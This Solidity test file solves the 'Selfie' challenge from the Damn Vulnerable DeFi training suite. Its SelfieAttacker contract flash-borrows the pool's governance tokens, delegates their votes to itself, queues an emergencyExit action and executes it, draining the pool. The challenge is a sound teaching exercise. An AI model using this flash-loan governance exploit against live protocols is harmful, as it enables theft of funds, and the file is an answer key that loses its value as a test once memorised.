// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity ^0.8.0;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableVotes} from "../../src/DamnValuableVotes.sol";
import {SimpleGovernance} from "../../src/selfie/SimpleGovernance.sol";
import {SelfiePool} from "../../src/selfie/SelfiePool.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

contract SelfieChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant TOKEN_INITIAL_SUPPLY = 2_000_000e18;
    uint256 constant TOKENS_IN_POOL = 1_500_000e18;

    DamnValuableVotes token;
    SimpleGovernance governance;
    SelfiePool pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        startHoax(deployer);
        token = new DamnValuableVotes(TOKEN_INITIAL_SUPPLY);
        governance = new SimpleGovernance(token);
        pool = new SelfiePool(token, governance);
        token.transfer(address(pool), TOKENS_IN_POOL);
        vm.stopPrank();
    }

    function test_assertInitialState() public view {
        assertEq(address(pool.token()), address(token));
        assertEq(address(pool.governance()), address(governance));
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(pool.maxFlashLoan(address(token)), TOKENS_IN_POOL);
        assertEq(pool.flashFee(address(token), 0), 0);
    }

    function test_selfie() public checkSolvedByPlayer {
        SelfieAttacker attacker = new SelfieAttacker(
            address(pool),
            address(governance),
            address(token),
            recovery
        );
        attacker.startAttack();
        vm.warp(block.timestamp + 2 days);
        attacker.executeProposal();
    }

    function _isSolved() private view {
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");
        assertEq(token.balanceOf(recovery), TOKENS_IN_POOL, "Not enough tokens in recovery account");
    }
}

contract SelfieAttacker is IERC3156FlashBorrower {
    SelfiePool pool;
    SimpleGovernance governance;
    DamnValuableVotes token;
    address recovery;
    uint256 public actionId;
    bytes32 private constant CALLBACK_SUCCESS = keccak256("ERC3156FlashBorrower.onFlashLoan");

    constructor(address _pool, address _governance, address _token, address _recovery) {
        pool = SelfiePool(_pool);
        governance = SimpleGovernance(_governance);
        token = DamnValuableVotes(_token);
        recovery = _recovery;
    }

    function startAttack() external {
        uint256 amount = pool.maxFlashLoan(address(token));
        pool.flashLoan(this, address(token), amount, "");
    }

    function onFlashLoan(
        address _initiator,
        address /*_token*/,
        uint256 _amount,
        uint256 /*_fee*/,
        bytes calldata /*_data*/
    ) external returns (bytes32) {
        require(msg.sender == address(pool), "not pool");
        require(_initiator == address(this), "not initiator");

        token.delegate(address(this));

        bytes memory payload = abi.encodeWithSignature("emergencyExit(address)", recovery);
        actionId = governance.queueAction(address(pool), 0, payload);

        token.approve(address(pool), _amount);
        return CALLBACK_SUCCESS;
    }

    function executeProposal() external {
        governance.executeAction(actionId);
    }
}
